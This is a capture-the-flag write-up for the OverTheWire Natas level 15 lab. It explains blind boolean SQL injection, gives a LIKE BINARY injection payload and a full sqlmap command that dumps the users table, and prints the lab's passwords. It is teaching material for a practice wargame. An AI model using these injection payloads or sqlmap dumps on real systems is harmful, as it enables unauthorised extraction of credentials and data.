INSTRUCTION:

http://natas15.natas.labs.overthewire.org
username: natas15   password: AwWj0w5cvxrZiONgZ9J5stNVkmxdk39J
A box "Find out if a user exists". You type a username, it only tells you "This user exists." or "This user doesn't exist." "View sourcecode" available. Goal: natas16 password.

SOLUTION:

source shows another concatenated query:
  SELECT * from users where username="$user"
but this time the page NEVER prints any data, it only tells me whether the query returned a row or not (exists / doesn't exist). thats a boolean oracle = blind SQL injection. i cant read the password directly, but i can ASK yes/no questions about it and read the answer from "exists vs doesn't exist".

the trick is to ask, for the natas16 user, "does your password match this pattern?" one character at a time:
  username = natas16" AND password LIKE BINARY "a%" -- -
if "exists" comes back, the password starts with "a". walk position by position (a%, aa%, ab%, ... ) building the password char by char. LIKE BINARY makes it case-sensitive.

doing that by hand for 32 chars is painful, so i let sqlmap automate the boolean extraction:
  ./sqlmap.py --delay=0.5 --auth-type=Basic --auth-cred=natas15:AwWj0w5cvxrZiONgZ9J5stNVkmxdk39J \
    -u http://natas15.natas.labs.overthewire.org/index.php --method=POST --data "username=natas16" \
    --dbms=mysql --technique=B --string="This user exists" --level 5 \
    -D natas15 -T users -C username,password --dump --batch

it dumps the users table:
natas16 : WaIHEacj63wnNIBROHeqi3p9t0m5nhmh

password for natas16:
WaIHEacj63wnNIBROHeqi3p9t0m5nhmh

KNOWLEDGE:

blind SQL injection = the app is injectable but doesn't show query results, it only leaks ONE bit (true/false) through its behaviour ("exists" vs not, page changes, etc). you extract data by asking boolean questions: substring/LIKE/ASCII comparisons character by character. --technique=B tells sqlmap to use Boolean-based blind, and --string is the marker text that means "true". it's slow but fully recovers the data. tooling like sqlmap just automates thousands of these yes/no requests.
